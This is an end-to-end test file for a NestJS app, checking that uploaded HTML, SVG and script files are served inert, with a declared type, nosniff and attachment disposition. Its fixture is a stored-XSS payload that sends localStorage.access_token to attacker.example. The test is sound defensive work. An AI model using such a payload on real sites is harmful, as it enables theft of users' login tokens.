import { Test, TestingModule } from '@nestjs/testing';
import { INestApplication, HttpStatus } from '@nestjs/common';
import * as request from 'supertest';
import * as fs from 'fs';
import * as path from 'path';
import { AppModule } from './../src/app.module';
import { PrismaService } from './../src/prisma/prisma.service';
import { JwtService } from '@nestjs/jwt';
import { Role } from '@prisma/client';

/**
 * Uploaded files were served in a way that let them execute on the app origin.
 *
 * POST /api/uploads/upload/:folder takes any name and any content from any
 * authenticated user. GET /api/uploads/:folder/:filename is @Public() and used
 * to pipe the raw bytes back with no Content-Type at all, and helmet was never
 * wired up so there was no X-Content-Type-Options either. With nothing
 * declared, browsers sniff the body, so an <html><script> payload rendered as
 * HTML.
 *
 * In the default deployment the Next.js export and the API are served by the
 * same Express process on one origin, and the SPA keeps its bearer token in
 * localStorage.access_token, so that script ran on the app origin and could
 * read the token of whoever opened the link, up to and including SUPER_ADMIN.
 *
 * The fix is that the server declares the type and never the uploader: a
 * strict extension map, nosniff always, and inline disposition only for types
 * that cannot carry script. Uploading an .html file is still allowed, because
 * task attachments are general-purpose; rendering it here is not.
 */
describe('Uploaded files cannot execute on the app origin (e2e)', () => {
  jest.setTimeout(60000);

  let app: INestApplication;
  let prisma: PrismaService;
  let jwt: JwtService;

  const stamp = `${Date.now()}`;
  const rnd = () => Math.random().toString(36).slice(2, 8);
  const createdUserIds: string[] = [];
  const writtenPaths: string[] = [];
  let token: string;

  const PAYLOAD = Buffer.from(
    '<html><script>fetch("https://attacker.example/?t="+localStorage.access_token)</script></html>',
  );

  const uploadDir = process.env.UPLOAD_DIR || './uploads';

  beforeAll(async () => {
    const moduleFixture: TestingModule = await Test.createTestingModule({
      imports: [AppModule],
    }).compile();
    app = moduleFixture.createNestApplication();
    await app.init();
    prisma = app.get(PrismaService);
    jwt = app.get(JwtService);

    const user = await prisma.user.create({
      data: {
        email: `upx-${stamp}-${rnd()}@example.com`,
        password: 'x',
        firstName: 'Up',
        lastName: 'Loader',
        role: Role.MEMBER,
      },
    });
    createdUserIds.push(user.id);
    token = jwt.sign({ sub: user.id, email: user.email, role: Role.MEMBER });
  });

  afterAll(async () => {
    for (const p of writtenPaths) {
      try {
        if (fs.existsSync(p)) fs.unlinkSync(p);
      } catch {
        /* best effort */
      }
    }
    await prisma.user.deleteMany({ where: { id: { in: createdUserIds } } });
    await app.close();
  });

  const upload = async (filename: string, body: Buffer, contentType: string) => {
    const res = await request(app.getHttpServer())
      .post('/api/uploads/upload/avatars')
      .set('Authorization', `Bearer ${token}`)
      .attach('file', body, { filename, contentType });
    if (res.status === HttpStatus.CREATED && res.body?.key) {
      writtenPaths.push(path.join(uploadDir, res.body.key));
    }
    return res;
  };

  it('serves an uploaded HTML file as an inert download, not as HTML', async () => {
    const uploaded = await upload('x.html', PAYLOAD, 'text/html');
    expect(uploaded.status).toBe(HttpStatus.CREATED);

    const key: string = uploaded.body.key;
    const res = await request(app.getHttpServer()).get(`/api/uploads/${key}`);

    expect(res.status).toBe(HttpStatus.OK);

    // The three things that together made this executable.
    expect(res.headers['content-type']).toBeDefined();
    expect(res.headers['content-type']).not.toMatch(/text\/html/i);
    expect(res.headers['x-content-type-options']).toBe('nosniff');
    expect(res.headers['content-disposition']).toMatch(/^attachment/);
  });

  it('declares a type for every uploaded file, whatever the extension', async () => {
    for (const name of ['x.html', 'x.htm', 'x.svg', 'x.xhtml', 'x.js', 'x.xml', 'x.unknownext']) {
      const uploaded = await upload(name, PAYLOAD, 'text/html');
      expect(uploaded.status).toBe(HttpStatus.CREATED);

      const res = await request(app.getHttpServer()).get(`/api/uploads/${uploaded.body.key}`);
      expect(res.status).toBe(HttpStatus.OK);
      expect(res.headers['x-content-type-options']).toBe('nosniff');
      expect(res.headers['content-type']).not.toMatch(/html|svg|xml|javascript/i);
      expect(res.headers['content-disposition']).toMatch(/^attachment/);
    }
  });

  it('ignores the Content-Type the uploader claims', async () => {
    // A .png body announced as text/html must still come back as an image.
    const uploaded = await upload(
      'real.png',
      Buffer.from('\x89PNG\r\n\x1a\nnot-really'),
      'text/html',
    );
    expect(uploaded.status).toBe(HttpStatus.CREATED);

    const res = await request(app.getHttpServer()).get(`/api/uploads/${uploaded.body.key}`);
    expect(res.headers['content-type']).toMatch(/image\/png/);
    expect(res.headers['x-content-type-options']).toBe('nosniff');
  });

  it('still serves a genuine image inline, so avatars keep working', async () => {
    const uploaded = await upload(
      'avatar.png',
      Buffer.from('\x89PNG\r\n\x1a\npixels'),
      'image/png',
    );
    expect(uploaded.status).toBe(HttpStatus.CREATED);

    const res = await request(app.getHttpServer()).get(`/api/uploads/${uploaded.body.key}`);
    expect(res.status).toBe(HttpStatus.OK);
    expect(res.headers['content-type']).toMatch(/image\/png/);
    expect(res.headers['content-disposition']).toMatch(/^inline/);
  });

  it('does not let one upload overwrite another of the same name', async () => {
    const first = await upload('avatar.png', Buffer.from('first'), 'image/png');
    const second = await upload('avatar.png', Buffer.from('second'), 'image/png');

    expect(first.body.key).not.toBe(second.body.key);
    // And the name is not the attacker's to choose.
    expect(first.body.key).not.toMatch(/avatar\.png$/);

    // Served as a download, so supertest leaves the bytes in body, not text.
    const a = await request(app.getHttpServer()).get(`/api/uploads/${first.body.key}`);
    expect(Buffer.from(a.body).toString()).toBe('first');
  });

  it('sets nosniff on responses generally, not only on uploads', async () => {
    const res = await request(app.getHttpServer()).get('/api/uploads/avatars/does-not-exist.png');
    expect(res.headers['x-content-type-options']).toBe('nosniff');
  });
});
